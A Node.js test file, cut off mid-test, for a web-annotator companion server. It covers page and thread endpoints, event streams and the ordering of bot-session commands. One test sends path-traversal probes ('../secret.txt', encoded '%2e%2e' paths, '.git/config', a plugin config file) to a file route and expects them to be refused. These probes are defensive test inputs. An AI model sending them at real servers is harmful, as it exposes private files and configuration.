#!/usr/bin/env node
// Endpoint + choreography tests for the web-annotator companion.
// No framework: sequential async checks, non-zero exit on the first failure
// class. The bridge is always the mock (test/mock-bridge.mjs) — the real
// python bridge is never spawned, and one server here runs with no mock at
// all to prove the bridge really is lazy.
//
//   node frontends/plugin/test/companion.test.mjs
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import net from 'node:net';
import http from 'node:http';
import path from 'node:path';
import zlib from 'node:zlib';
import crypto from 'node:crypto';
import { spawn, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import {
  createHarness, sleep, request, GET, POST, FORM, getBytes, cookieJar,
} from './harness.mjs';
import { createRequire } from 'node:module';

// The reader's length instruction, verbatim (chat.mjs VERBOSITY_LINE): the last
// line of every turn. It carries the escape hatch too — a capped answer may keep
// its long half behind a <!--more--> marker rather than come out truncated.
const MORE_LINE = ' If there is genuinely more worth saying, keep the capped answer complete, then put a line containing exactly <!--more--> and write the long version after it — the reader gets it behind a "▸ more" they can open.';
const LEN_SHORT = 'Reply like a human in a chat: 2-3 crisp sentences, 60 words max, no essay structure, no filler — unless the reader explicitly asks for a longer or more detailed answer in their message; then take the space the question needs.' + MORE_LINE;
const LEN_LONG = 'Reply conversationally: at most 4-5 sentences, 120 words max — unless the reader explicitly asks for a longer or more detailed answer in their message; then take the space the question needs.' + MORE_LINE;


const TEST = path.dirname(fileURLToPath(import.meta.url));
const PLUGIN = path.resolve(TEST, '..');
const SERVER = path.join(PLUGIN, 'server.mjs');
const MOCK = path.join(TEST, 'mock-bridge.mjs');
const PLUGIN_DIR = PLUGIN;
// the extension's own anchoring code, loaded exactly as the phone loads it
const Anchor = createRequire(import.meta.url)(path.join(PLUGIN, 'extension', 'anchor.js'));
const store_hasSnapshot = (dir, key) => fs.existsSync(path.join(dir, 'snapshots', `${key}.html`));

// The scaffolding — runner, poller, throwaway root, a companion on a random
// port, JSON over HTTP — is test/harness.mjs, shared with every other suite
// that drives a real server. It was a private copy here, as in eight others.
//
// The 8s patience is this file's own, deliberately shorter than the tree's
// 10s: nothing here waits on more than one bridge child.
//
// ONE BRIDGE CHILD, everywhere in this file. Almost every test here is about
// what a single child is told and in what order — the choreography, the
// envelope, the sid capture — and it reads that off one shared mock log. A pool
// would split those lines across processes and prove nothing it was written to
// prove. `bridge_pool: 1` is also the exact behaviour that shipped before the
// pool existed, so this file remains the proof that the degenerate case still
// is what it was. Parallelism itself is test/parallel.test.mjs.
const {
  test, waitFor, tmp: tmpRoot, startServer, cleanup, spawned, SECRETS, passed, failures,
} = createHarness({
  // (PLUGIN_MEMORY_HOSTNAME, PLUGIN_PUBLIC_HOSTNAMES: the names an install configures; there are no built-in ones)
  server: SERVER, tag: 'x', waitMs: 8000, env: { PLUGIN_BRIDGE_POOL: '1', PLUGIN_MEMORY_HOSTNAME: 'memorizer.botference.com', PLUGIN_PUBLIC_HOSTNAMES: 'discuss.botference.com,plugin.botference.com' },
});


// SSE client: every event lands in `events`, tests wait on predicates
function openEvents(base, query = '') {
  const events = [];
  const req = http.get(base + '/events' + query, res => {
    let buf = '';
    res.on('data', c => {
      buf += c;
      let i;
      while ((i = buf.indexOf('\n\n')) >= 0) {
        const chunk = buf.slice(0, i); buf = buf.slice(i + 2);
        for (const line of chunk.split('\n')) {
          if (!line.startsWith('data: ')) continue;
          try { events.push(JSON.parse(line.slice(6))); } catch { }
        }
      }
    });
  });
  req.end();
  return { events, close: () => req.destroy() };
}
// minimal WS client: handshake + read one unmasked server text frame
function wsHello(base) {
  return new Promise((resolve, reject) => {
    const { hostname, port } = new URL(base);
    const key = crypto.randomBytes(16).toString('base64');
    const sock = net.connect(Number(port), hostname, () => {
      sock.write(`GET /ws HTTP/1.1\r\nHost: ${hostname}:${port}\r\nUpgrade: websocket\r\n`
        + `Connection: Upgrade\r\nSec-WebSocket-Key: ${key}\r\nSec-WebSocket-Version: 13\r\n\r\n`);
    });
    let buf = Buffer.alloc(0);
    sock.on('data', d => {
      buf = Buffer.concat([buf, d]);
      const head = buf.indexOf('\r\n\r\n');
      if (head < 0) return;
      const status = buf.slice(0, head).toString();
      const frames = buf.slice(head + 4);
      if (frames.length < 2) return;
      const len = frames[1] & 0x7f; // server frames are unmasked and small
      if (frames.length < 2 + len) return;
      sock.destroy();
      resolve({ status: status.split('\r\n')[0], payload: frames.slice(2, 2 + len).toString() });
    });
    sock.on('error', reject);
    setTimeout(() => { sock.destroy(); reject(new Error('ws timeout')); }, 4000);
  });
}
const inputs = logFile => fs.readFileSync(logFile, 'utf8').trim().split('\n')
  .filter(Boolean).map(l => JSON.parse(l)).filter(e => e.type === 'input').map(e => e.text);
const allLines = logFile => fs.readFileSync(logFile, 'utf8').trim().split('\n')
  .filter(Boolean).map(l => JSON.parse(l));

// --- fixtures -----------------------------------------------------------
const PAGE1 = 'https://ledger.test/2026/night-trains';
const PAGE2 = 'https://ledger.test/2026/track-charges';
const TITLE1 = 'The Quiet Return of the Night Train';
const QUOTE1 = 'The math only works if the trains run full.';
const ARTICLE = 'For most of the last two decades the night train was treated as a museum piece with a timetable.';
const ARTICLE2 = 'REWRITTEN: the sleeper order book has doubled since the draft you saw.';

// A real .docx, built here rather than checked in as a binary: the companion's
// zip reader has to walk a genuine central directory, so the test writes one
// (stored AND deflated entries, so both branches are exercised).
const crc32 = zlib.crc32 ? d => zlib.crc32(d) : () => 0;
function zipFile(entries) {
  const local = [];
  const central = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.from(e.data, 'utf8');
    const method = e.store ? 0 : 8;
    const comp = method ? zlib.deflateRawSync(data) : data;
    const crc = crc32(data);
    const head = Buffer.alloc(30);
    head.writeUInt32LE(0x04034b50, 0); head.writeUInt16LE(20, 4); head.writeUInt16LE(method, 8);
    head.writeUInt32LE(crc, 14); head.writeUInt32LE(comp.length, 18); head.writeUInt32LE(data.length, 22);
    head.writeUInt16LE(name.length, 26);
    local.push(head, name, comp);
    const cd = Buffer.alloc(46);
    cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6);
    cd.writeUInt16LE(method, 10); cd.writeUInt32LE(crc, 16);
    cd.writeUInt32LE(comp.length, 20); cd.writeUInt32LE(data.length, 24);
    cd.writeUInt16LE(name.length, 28); cd.writeUInt32LE(offset, 42);
    central.push(cd, name);
    offset += head.length + name.length + comp.length;
  }
  const cdBuf = Buffer.concat(central);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12); eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, cdBuf, eocd]);
}
const COMMENTS_XML = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
  + '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
  + '<w:comment w:id="1" w:author="Priya Raman" w:date="2026-08-01T09:00:00Z" w:initials="PR">'
  + '<w:p><w:r><w:t xml:space="preserve">The load-factor claim needs a </w:t></w:r>'
  + '<w:r><w:t>source.</w:t></w:r></w:p></w:comment>'
  + '<w:comment w:id="2" w:author="Tom &amp; Co" w:date="2026-08-02T11:30:00Z" w:initials="TC">'
  + '<w:p><w:r><w:t>Agreed &amp; noted.</w:t></w:r></w:p>'
  + '<w:p><w:r><w:t>Second paragraph of the same comment.</w:t></w:r></w:p></w:comment>'
  + '<w:comment w:id="3" w:author="Empty" w:date="2026-08-02T11:31:00Z"><w:p/></w:comment>'
  + '</w:comments>';
const docxB64 = () => zipFile([
  { name: '[Content_Types].xml', data: '<Types/>', store: true },
  { name: 'word/document.xml', data: '<w:document><w:body/></w:document>' },
  { name: 'word/comments.xml', data: COMMENTS_XML },
]).toString('base64');

async function main() {
  const root = tmpRoot('root');
  const vault = tmpRoot('vault');
  const logFile = path.join(root, 'bridge-log.jsonl');
  fs.mkdirSync(path.join(root, '.botference', 'plugin'), { recursive: true });
  fs.writeFileSync(path.join(root, '.botference', 'plugin', 'config.json'),
    JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));

  const srv = await startServer({
    root,
    env: {
      PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
      MOCK_BRIDGE_LOG: logFile,
      MOCK_TURN_DELAY_MS: '250',
      PLUGIN_SID_WAIT_MS: '600', // the sid-capture wait, shortened for tests
    },
  });
  const base = srv.base;
  const stream = openEvents(base);
  await waitFor(() => stream.events.some(e => e.type === 'hello'), 'sse hello');

  // --- health / lazy bridge --------------------------------------------
  await test('health reports a stopped bridge before any mention', async () => {
    const r = await GET(base, '/health');
    assert.equal(r.status, 200);
    assert.deepEqual(r.json, { ok: true, capabilities: { draft_blog: 1 }, bridge: 'stopped', queue: 0, queues: [],
      // the owner is told how many blygs the Hub follows (the extension's feed icon asks)
      hub_follows: 0,
      // the pool exists from the first moment; its child does not
      bridges: { live: 1, max: 1, workspace: 0, blog: 0 } });
    assert.equal(fs.existsSync(logFile), false, 'bridge must not spawn before a bot turn');
  });

  await test('GET /models before the bridge has ever run reports the empty state', async () => {
    const r = await GET(base, '/models');
    assert.deepEqual(r.json, {
      ok: true, current: null, options: null, status: null,
      // effort is the exception: the child's argparse defaults are knowable
      // before it exists, and no bridge event ever reports the live level
      effort: { current: { claude: 'medium', codex: 'medium' }, options: null },
      // the command table, likewise, is the bridge's to announce
      commands: null,
      verbosity: 'short', first_reply: 'alternate',
      // which auth each agent would spawn with — status, never key material
      keys: { claude: 'unset', codex: 'unset', modes: { claude: 'auto', codex: 'auto' } },
      bridge: 'stopped',
    });
  });

  // --- the tab icon -----------------------------------------------------
  // Browsers ask for /favicon.ico whether or not anything linked it, so the
  // only two possible states are "serves the braid" and "404 in every log".
  await test('/favicon.ico serves the extension’s own icon', async () => {
    const r = await getBytes(base, '/favicon.ico');
    assert.equal(r.status, 200);
    assert.equal(r.headers['content-type'], 'image/png');
    const onDisk = fs.readFileSync(path.join(PLUGIN_DIR, 'extension', 'icons', 'icon128.png'));
    assert.ok(r.buf.equals(onDisk), 'the bytes are the icon file, unaltered');
    assert.equal(r.buf.subarray(0, 8).toString('latin1'), '\x89PNG\r\n\x1a\n', 'and they are a png');
    assert.match(String(r.headers['cache-control'] || ''), /max-age=\d+/, 'asked for once, then cached');
    // /favicon.png is the same picture under the name a <link> would use
    const png = await getBytes(base, '/favicon.png');
    assert.equal(png.status, 200);
    assert.ok(png.buf.equals(onDisk));
  });

  await test('every hosted view links it, so no tab is left blank', async () => {
    const pages = await GET(base, '/pages', { accept: 'text/html' });
    assert.match(pages.body, /<link rel="icon" type="image\/png" href="\/favicon\.ico">/);
  });

  await test('ws /ws upgrades and sends hello', async () => {
    const { status, payload } = await wsHello(base);
    assert.match(status, /101/);
    assert.equal(JSON.parse(payload).type, 'hello');
  });

  // --- page CRUD --------------------------------------------------------
  await test('GET /page on an unknown url returns page:null', async () => {
    const r = await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`);
    // `turns`: the companion's record of what is running there — nothing
    assert.deepEqual(r.json, { ok: true, page: null, turns: [] });
  });

  await test('POST /page creates the shell record', async () => {
    const r = await POST(base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    assert.equal(r.status, 200);
    assert.equal(r.json.version, 1);
    assert.equal(r.json.url, PAGE1);
    assert.equal(r.json.title, TITLE1);
    assert.equal(r.json.site, 'ledger.test');
    assert.equal(r.json.session_id, null);
    assert.deepEqual(r.json.threads, []);
    assert.deepEqual(r.json.page_chat, []);
    const key = crypto.createHash('sha1').update(PAGE1).digest('hex');
    assert.ok(fs.existsSync(path.join(root, '.botference', 'plugin', 'pages', `${key}.json`)));
  });

  await test('GET /index lists the page', async () => {
    const r = await GET(base, '/index');
    const key = crypto.createHash('sha1').update(PAGE1).digest('hex');
    assert.equal(r.json[key].url, PAGE1);
    assert.equal(r.json[key].threads, 0);
  });

  await test('url normalization folds utm params, hash and trailing slash', async () => {
    const messy = `${PAGE1}/?utm_source=newsletter&utm_medium=email#section-2`;
    const r = await GET(base, `/page?url=${encodeURIComponent(messy)}`);
    assert.equal(r.json.url, PAGE1, 'messy url must resolve to the same record');
  });

  // --- a file the bots made ----------------------------------------------
  // A bot saved two plots under `work/artifacts/` and linked them the way the
  // council web UI does — `/files/work/artifacts/tail.svg`. The companion had
  // no such route, so the link resolved against the ARTICLE's own origin and
  // 404'd, and the reader saw nothing. It answers now, under three top folders
  // and no others.
  {
    const artdir = path.join(root, 'work', 'artifacts');
    fs.mkdirSync(artdir, { recursive: true });
    fs.writeFileSync(path.join(artdir, 'tail.svg'),
      '<svg xmlns="http://www.w3.org/2000/svg"><title>tail</title></svg>');
    fs.mkdirSync(path.join(root, 'projects', 'p1'), { recursive: true });
    fs.writeFileSync(path.join(root, 'projects', 'p1', 'notes.md'), '# notes\n');
    fs.writeFileSync(path.join(root, 'secret.txt'), 'not yours');
    fs.mkdirSync(path.join(root, '.botference', 'plugin'), { recursive: true });

    await test('GET /files serves a plot the bots saved, with its own type', async () => {
      const r = await getBytes(base, '/files/work/artifacts/tail.svg');
      assert.equal(r.status, 200);
      assert.equal(r.headers['content-type'], 'image/svg+xml');
      assert.equal(r.headers['cache-control'], 'no-store');
      assert.match(r.buf.toString(), /<title>tail<\/title>/);
    });

    await test('…and a file under projects/, and as a data url for the drawer', async () => {
      const md = await GET(base, '/files/projects/p1/notes.md');
      assert.equal(md.status, 200);
      assert.match(md.headers['content-type'], /^text\/plain/);
      const j = await GET(base, '/files/work/artifacts/tail.svg?as=json');
      assert.equal(j.json.ok, true);
      assert.equal(j.json.mime, 'image/svg+xml');
      assert.equal(j.json.name, 'tail.svg');
      assert.match(j.json.data_url, /^data:image\/svg\+xml;base64,/);
      assert.match(Buffer.from(j.json.data_url.split(',')[1], 'base64').toString(),
        /<title>tail<\/title>/);
    });

    await test('…and refuses everything that is not under one of the three folders', async () => {
      for (const bad of [
        '/files/../secret.txt',
        '/files/work/../../secret.txt',
        '/files/%2e%2e/secret.txt',
        '/files/work/artifacts/%2e%2e/%2e%2e/%2e%2e/secret.txt',
        '/files/.botference/plugin/config.json',
        '/files/.git/config',
        '/files/secret.txt',
        '/files/',
        '/files/work/artifacts/nope.svg',
      ]) {
        const r = await GET(base, bad);
        assert.ok(r.status === 403 || r.status === 404,
          bad + ' must not be served (got ' + r.status + ')');
        assert.notEqual(r.body, 'not yours', bad + ' escaped the workspace');
      }
    });
  }

  // --- threads & replies ------------------------------------------------
  let t1 = null;
  await test('POST /thread creates a thread with the first message', async () => {
    const r = await POST(base, '/thread', {
      url: PAGE1, quote: QUOTE1, prefix: 'around and it costs. ', suffix: ' Operators talk about',
      msg: { text: 'This is the whole argument of the piece.' },
    });
    t1 = r.json.thread;
    assert.equal(r.json.ok, true);
    assert.match(t1.id, /^t-\d+-[0-9a-f]{4}$/);
    assert.equal(t1.orphaned, false);
    assert.equal(t1.msgs.length, 1);
    assert.equal(t1.msgs[0].author, 'angadh');
    assert.equal(r.json.queued, undefined, 'no mention → no bot turn');
  });

  // WHERE A PASSAGE IS, on a document with no page numbers. A PDF thread sends
  // `page`; a thread made on an ordinary article sends the heading it sat under
  // and which copy of the words it is. Both are soft, both are stored only when
  // they say something, and a client that sends neither writes exactly the
  // record it always did.
  const WPAGE = 'https://ledger.test/where-a-passage-is';
  await test('POST /thread stores where an article passage is', async () => {
    const r = await POST(base, '/thread', {
      url: WPAGE, quote: 'the same sentence twice', prefix: 'a', suffix: 'b',
      section: '  What the numbers   say  ', ordinal: 2, occurrences: 3,
      msg: { text: 'the second one.' },
    });
    const t = r.json.thread;
    assert.equal(t.section, 'What the numbers say', 'the heading is stored, collapsed');
    assert.equal(t.ordinal, 2);
    assert.equal(t.occurrences, 3);
    const page = (await GET(base, `/page?url=${encodeURIComponent(WPAGE)}`)).json;
    const back = page.threads.find(x => x.id === t.id);
    assert.equal(back.section, 'What the numbers say', 'and echoed back off disk');
    assert.equal(back.ordinal, 2);
  });

  await test('…and stores nothing where there is nothing to say', async () => {
    const r = await POST(base, '/thread', {
      url: WPAGE, quote: 'a passage under no heading', prefix: 'a', suffix: 'b',
      msg: { text: 'no heading here.' },
    });
    const t = r.json.thread;
    assert.equal('section' in t, false, 'no heading, no field');
    assert.equal('ordinal' in t, false);
    assert.equal('occurrences' in t, false);
    // …nor a position that is not a position: one occurrence, or an ordinal
    // past its own count, is dropped rather than written down
    const one = (await POST(base, '/thread', {
      url: WPAGE, quote: 'a passage that occurs once', prefix: 'a', suffix: 'b',
      section: 'Method', ordinal: 1, occurrences: 1,
      msg: { text: 'only once.' },
    })).json.thread;
    assert.equal(one.section, 'Method');
    assert.equal('ordinal' in one, false, 'one occurrence is not a position');
    const junk = (await POST(base, '/thread', {
      url: WPAGE, quote: 'a passage with a nonsense position', prefix: 'a', suffix: 'b',
      section: { evil: 1 }, ordinal: 'two', occurrences: 99999,
      msg: { text: 'nonsense.' },
    })).json.thread;
    assert.equal('section' in junk, false, 'a non-string heading is not a heading');
    assert.equal('ordinal' in junk, false);
  });

  await test('POST /reply appends to a thread and to the page chat', async () => {
    const a = await POST(base, '/reply', { url: PAGE1, thread_id: t1.id, text: 'Second thought.' });
    assert.equal(a.json.msg.text, 'Second thought.');
    // (The page-chat half of this moved to "returning to the first page"
    // below on 2026-11-06: an untagged page-chat message now summons the
    // room, and a turn here would spend the cold bridge the next test is
    // about. That test appends to the page chat through the same door.)
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(page.threads[0].msgs.length, 2);
    assert.equal(page.page_chat.length, 0);
    assert.equal(page.threads.length, 1);
  });

  await test('POST /reply to an unknown thread 404s', async () => {
    const r = await POST(base, '/reply', { url: PAGE1, thread_id: 't-nope', text: 'hi' });
    assert.equal(r.status, 404);
    assert.equal(r.json.ok, false);
  });

  await test('mutations broadcast page invalidation events', () => {
    assert.ok(stream.events.some(e => e.type === 'page' && e.url === PAGE1));
  });

  // --- the bot turn -----------------------------------------------------
  await test('a mention queues a turn, streams, and persists the reply', async () => {
    const before = stream.events.length;
    const r = await POST(base, '/reply', {
      url: PAGE1, thread_id: t1.id, text: '@claude does that hold outside peak season?',
      article_text: ARTICLE,
    });
    assert.equal(r.json.queued, true);
    assert.equal(r.json.position, 1);
    // the very first mention finds the bridge cold, and the answer says so:
    // the drawer shows "waking the agents…" instead of a flat "queued…" for
    // the ten or twenty seconds a spawn takes
    assert.equal(r.json.wait, 'bridge_starting',
      'the first mention reports that the bridge is being started');
    const since = () => stream.events.slice(before);
    const chat = kind => since().filter(e => e.type === 'chat' && e.kind === kind);
    await waitFor(() => chat('turn-start').length, 'turn-start');
    await waitFor(() => chat('turn-end').length, 'turn-end');
    assert.deepEqual(chat('turn-start')[0].agents, ['claude'], 'turn-start names the engaged agent');
    assert.deepEqual(chat('turn-end')[0].agents, ['claude'], 'turn-end echoes it');
    const reply = chat('reply')[0];
    assert.ok(reply, 'a reply event');
    assert.equal(reply.url, PAGE1);
    assert.equal(reply.target, t1.id);
    assert.equal(reply.msg.author, 'claude');
    assert.equal(reply.msg.text, 'MOCK claude reply.');
    const deltas = chat('stream').map(e => e.text).join('');
    assert.equal(deltas, 'MOCK claude reply.', 'streamed text accumulates to the final text');
    assert.equal(chat('stream')[0].model, 'claude');
    assert.ok(chat('stream-done').length, 'a stream-done event');
    assert.ok(since().some(e => e.type === 'bridge' && e.state === 'running'), 'bridge state event');
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    // `kind` is what sort of document it is (the adapter's word, inferred from
    // the url where nothing said) and `session_title` is what the botference
    // chat behind it is currently called — both belong on the record. The
    // article text does not, and this list is how that stays true.
    // (`turns` rides on every GET /page — what is running now, never stored)
    assert.deepEqual(Object.keys(page).filter(k => k !== 'turns'), ['version', 'url', 'title', 'site', 'kind', 'created_at',
      'updated_at', 'session_id', 'threads', 'page_chat', 'session_title'],
    'article_text is never persisted');
    const msgs = page.threads[0].msgs;
    assert.equal(msgs.length, 4);
    assert.equal(msgs[3].author, 'claude');
    assert.equal(msgs[3].text, 'MOCK claude reply.');
  });

  await test('the session choreography reached the bridge in order', () => {
    const sent = inputs(logFile);
    assert.deepEqual(sent.slice(0, 4), [
      '/project create Plugin pages',
      '/project open plugin-pages',
      '/new',
      `/rename ${TITLE1}`,
    ]);
    const turn = sent[4];
    assert.ok(turn.startsWith('@claude '), 'route prefix from the mention');
    assert.ok(turn.includes(`[web page: "${TITLE1}" · ${PAGE1}]`), 'first-turn page context');
    assert.ok(turn.includes(ARTICLE), 'article text rides the first turn');
    assert.ok(turn.includes(`> ${QUOTE1}`), 'the highlighted quote');
    assert.ok(turn.includes('Earlier in this thread:\nangadh: This is the whole argument of the piece.'),
      'thread history above the new message');
    assert.ok(turn.includes('and wrote:\n@claude does that hold outside peak season?'));
    // The BODY ends with the reader's length instruction — nothing may come
    // between their question and how long the answer should be. What follows
    // it is the turn's offers (a strikeout where one is possible, a question
    // for the vault, the project roster), which ride after the body precisely
    // so they can never do that.
    assert.ok(turn.includes('comment thread.\n' + LEN_SHORT),
      'the body ends with the reader\'s length instruction');
    assert.ok(turn.indexOf(LEN_SHORT) < turn.indexOf('a real gap in the reader'),
      'and the question-vault offer rides after it, never before');
  });

  await test('a turn tells the bridge which words are the reader\'s own (only those are watched)', () => {
    // the envelope replays the thread's history, so an old YouTube link would
    // ride every later turn; the controller scans `watch` and nothing else
    const lines = allLines(logFile).filter(e => e.type === 'input');
    assert.equal(lines[4].watch, '@claude does that hold outside peak season?');
    assert.ok(lines.slice(0, 4).every(e => !('watch' in e)), 'control steps carry no watch field');
  });

  await test('the session id from the projects event is stored on the page', async () => {
    // the sid only becomes visible after the turn, so the capture is a wait
    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      return p.session_id ? p : null;
    }, 'sid capture');
    assert.equal(page.session_id, 'sess-1');
  });

  await test('a second page gets its own /new, not another /project create', async () => {
    await POST(base, '/page', { url: PAGE2, title: 'Who Pays for the Small Hours', site: 'ledger.test' });
    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    const r = await POST(base, '/thread', {
      url: PAGE2, quote: 'four different infrastructure managers', prefix: 'pays ', suffix: ', on four',
      msg: { text: '@all is this actually the binding constraint?' },
    });
    assert.equal(r.json.queued, true);
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end on page 2');
    const sent = inputs(logFile).slice(sentBefore);
    assert.deepEqual(sent.slice(0, 2), ['/new', '/rename Who Pays for the Small Hours']);
    assert.equal(inputs(logFile).filter(t => t.startsWith('/project create')).length, 1);
    assert.ok(sent[2].startsWith('@all '), '@all routes to the room');
    const start = stream.events.slice(before).find(e => e.kind === 'turn-start');
    assert.deepEqual(start.agents, ['claude', 'codex'], '@all engages both agents');
    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(PAGE2)}`)).json;
      return p.session_id ? p : null;
    }, 'sid capture on page 2');
    // REGRESSION: the bridge's snapshot still says sess-1 while the new chat
    // is empty. Binding page 2 to sess-1 is the bug that put a new page in
    // another page's council chat.
    assert.equal(page.session_id, 'sess-2');
    assert.notEqual(page.session_id, 'sess-1', 'a new page never inherits the live session');
    const first = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(first.session_id, 'sess-1', 'and page 1 keeps its own');
    assert.deepEqual(page.threads[0].msgs.map(m => m.author), ['angadh', 'claude', 'codex']);
  });

  await test('who answers an @all turn first alternates per conversation, or is fixed by the setting', async () => {
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE2)}`)).json;
    const tid = page.threads[0].id;
    const allTurns = () => allLines(logFile).filter(e => e.type === 'input' && /^@all /.test(String(e.text)));
    assert.equal(allTurns().at(-1).first, 'claude', 'a conversation\'s first @all turn opens with Claude');
    const models = (await GET(base, '/models')).json;
    assert.equal(models.first_reply, 'alternate', 'alternate is the default, and the drawer is told');
    const reply = async text => {
      const before = stream.events.length;
      await POST(base, '/reply', { url: PAGE2, thread_id: tid, text });
      await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
      return allTurns().at(-1).first;
    };
    assert.equal(await reply('@all and the other side of it?'), 'codex', 'the next one flips');
    assert.equal(await reply('@all once more'), 'claude', '…and flips back');
    // one bot only: no `first`, and the alternation does not move
    const before = stream.events.length;
    await POST(base, '/reply', { url: PAGE2, thread_id: tid, text: '@claude just you' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
    const solo = allLines(logFile).filter(e => e.type === 'input').at(-1);
    assert.ok(solo.text.startsWith('@claude ') && !('first' in solo), 'a one-bot turn carries no first');
    assert.equal(await reply('@all and now?'), 'codex', 'the alternation is per @all turn');
    // the gear's fixed choices
    assert.equal((await POST(base, '/first-reply', { first: 'nobody' })).status, 400);
    assert.equal((await POST(base, '/first-reply', { first: 'codex' })).json.first_reply, 'codex');
    assert.equal(await reply('@all fixed?'), 'codex');
    assert.equal(await reply('@all still?'), 'codex', 'a fixed choice does not alternate');
    assert.equal((await POST(base, '/first-reply', { first: 'alternate' })).json.first_reply, 'alternate');
    assert.equal(await reply('@all back to taking turns'), 'claude', 'alternating resumes from the last turn');
  });

  await test('a page whose session is never confirmed stays unbound and says so', async () => {
    const url = 'https://ledger.test/2026/no-session';
    await POST(base, '/page', { url, title: 'No Session', site: 'ledger.test' });
    const before = stream.events.length;
    await POST(base, '/thread', {
      url, quote: 'unconfirmed', prefix: '', suffix: '',
      msg: { text: '@claude hello [mock:nosid]' },
    });
    const err = await waitFor(() => stream.events.slice(before)
      .find(e => e.type === 'chat' && e.kind === 'error'), 'capture failure error');
    assert.match(err.error, /couldn't create a session for this page/);
    assert.ok(stream.events.slice(before).some(e => e.kind === 'turn-end'), 'the turn still ends');
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.equal(page.session_id, null, 'better unbound than bound to a stranger');
    assert.equal(page.threads[0].msgs.length, 2, 'the reply is still kept');
  });

  await test('returning to the first page resumes its session', async () => {
    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude one more thing' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end after resume');
    const sent = inputs(logFile).slice(sentBefore);
    assert.equal(sent[0], '/resume sess-1');
    assert.ok(!sent[1].includes('[web page:'), 'page context is a first-turn-only prefix');
    assert.ok(sent[1].includes('The user asked about this page:'), 'page-chat envelope');
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    // the /resume replayed a `restored` room entry — it must not be persisted
    assert.deepEqual(page.page_chat.map(m => m.author), ['angadh', 'claude']);
  });

  // --- a rename follows the page into its chat, lazily -------------------
  // Renaming a page never wakes the bridge and never spends a turn of its own;
  // the NEXT thing that page has to say renames the botference chat behind it
  // first, and only once.
  await test('renaming a page renames its chat on the next turn, and only then', async () => {
    const url = 'https://ledger.test/2026/night-mail';
    await POST(base, '/page', { url, title: 'Night Mail', site: 'ledger.test' });
    let before = stream.events.length;
    await POST(base, '/thread', {
      url, quote: 'the mail still moves', prefix: '', suffix: '',
      msg: { text: '@claude does it?' },
    });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'first turn');
    const born = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
      return p.session_id ? p : null;
    }, 'sid capture');
    assert.equal(born.session_title, 'Night Mail', 'the record remembers what the chat was called');

    const sentBefore = inputs(logFile).length;
    const renamed = await POST(base, '/rename-page', { url, title: 'Night Mail (1936)' });
    assert.equal(renamed.status, 200);
    assert.equal(renamed.json.title, 'Night Mail (1936)');
    assert.deepEqual(inputs(logFile).slice(sentBefore), [], 'renaming spends no turn of its own');

    before = stream.events.length;
    await POST(base, '/reply', { url, thread_id: '__page__', text: '@claude and the sorting van?' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'second turn');
    const sent = inputs(logFile).slice(sentBefore);
    const rename = sent.indexOf('/rename Night Mail (1936)');
    assert.ok(rename >= 0, `the chat is renamed: ${JSON.stringify(sent)}`);
    const resume = sent.findIndex(t => t.startsWith('/resume '));
    if (resume >= 0) assert.ok(resume < rename, 'after the resume — the session renamed is this page\'s');
    assert.ok(sent.findIndex(t => t.startsWith('@claude ')) > rename, 'and before the turn itself');
    const after = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.equal(after.session_title, 'Night Mail (1936)');

    const sentAgain = inputs(logFile).length;
    before = stream.events.length;
    await POST(base, '/reply', { url, thread_id: '__page__', text: '@claude one more' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'third turn');
    assert.equal(inputs(logFile).slice(sentAgain).filter(t => t.startsWith('/rename ')).length, 0,
      'a name that has not moved is never renamed again');
  });

  await test('POST /interrupt reaches the bridge for the running page only', async () => {
    const before = stream.events.length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude and another' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-start'), 'turn-start');
    const wrong = await POST(base, '/interrupt', { url: 'https://elsewhere.test/x' });
    assert.equal(wrong.json.interrupted, false);
    const right = await POST(base, '/interrupt', { url: PAGE1 });
    assert.equal(right.json.interrupted, true);
    await waitFor(() => allLines(logFile).some(e => e.type === 'interrupt'), 'interrupt at the bridge');
